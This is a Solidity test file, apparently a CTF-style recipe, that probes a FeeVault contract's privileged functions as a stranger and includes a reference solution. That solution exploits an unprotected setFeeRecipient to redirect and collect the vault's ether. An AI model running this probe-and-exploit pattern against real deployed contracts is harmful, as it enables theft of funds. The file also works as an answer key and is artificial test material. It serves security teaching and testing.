// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {FeeVault} from "../src/FeeVault.sol";

interface Vm {
    function deal(address who, uint256 amount) external;
    function prank(address who) external;
    function startPrank(address who) external;
    function stopPrank() external;
    function snapshotState() external returns (uint256);
    function revertToState(uint256 id) external returns (bool);
}

// RECIPE FL-R-005: access-control probe.
//
// Calls every function that should be privileged as a stranger, each inside a
// state snapshot, and lists the ones that did not revert. Reuse AccessProbe;
// list your target's privileged calls in _privilegedCalls().

/// The reusable part.
abstract contract AccessProbe {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    struct Call {
        string label;
        bytes data;
    }

    /// Returns the labels of the calls that succeeded for `caller`. Nothing is kept:
    /// every call runs inside a snapshot that is rolled back.
    function _probe(address target, Call[] memory calls, address caller) internal returns (string[] memory open) {
        string[] memory found = new string[](calls.length);
        uint256 n;
        for (uint256 i; i < calls.length; i++) {
            uint256 snap = vm.snapshotState();
            vm.prank(caller);
            (bool ok,) = target.call(calls[i].data);
            vm.revertToState(snap);
            if (ok) found[n++] = calls[i].label;
        }
        open = new string[](n);
        for (uint256 i; i < n; i++) open[i] = found[i];
    }
}

abstract contract AccessScenario is AccessProbe {
    address internal constant PLAYER = address(0xA11CE);
    uint256 internal constant FEES = 7 ether;
    FeeVault internal vault;

    // 1. Scenario: the vault holds fees owed to its owner (this test contract).
    function setUp() public {
        vault = new FeeVault();
        vm.deal(address(vault), FEES);
    }

    /// CHANGE (1): every call that only the owner, an admin or a role should be able to make,
    /// with arguments that would hurt if a stranger got through.
    function _privilegedCalls() internal pure returns (Call[] memory c) {
        c = new Call[](3);
        c[0] = Call("setPaused(true)", abi.encodeCall(FeeVault.setPaused, (true)));
        c[1] = Call("transferOwnership(player)", abi.encodeCall(FeeVault.transferOwnership, (PLAYER)));
        c[2] = Call("setFeeRecipient(player)", abi.encodeCall(FeeVault.setFeeRecipient, (PLAYER)));
    }

    // 2. Win condition: the fees ended up with the player.
    function _isSolved() internal view returns (bool) {
        return address(vault).balance == 0 && PLAYER.balance == FEES;
    }

    // 3. The attempt.
    function _attempt() internal virtual;

    /// The probe on its own: exactly one privileged call is open to a stranger.
    function test_probeFindsOpenFunction() public {
        string[] memory open = _probe(address(vault), _privilegedCalls(), PLAYER);
        require(open.length == 1, "expected exactly one open function");
        require(keccak256(bytes(open[0])) == keccak256("setFeeRecipient(player)"), "unexpected open function");
        require(vault.feeRecipient() == address(this), "the probe must not change state");
    }

    function test_solved() public {
        require(!_isSolved(), "scenario must start unsolved");
        vm.startPrank(PLAYER);
        _attempt();
        vm.stopPrank();
        require(_isSolved(), "win condition not met");
    }
}

contract ReferenceSolution is AccessScenario {
    function _attempt() internal override {
        // CHANGE (2): turn the open function the probe found into an exploit.
        vault.setFeeRecipient(PLAYER);
        vault.collectFees();
    }
}
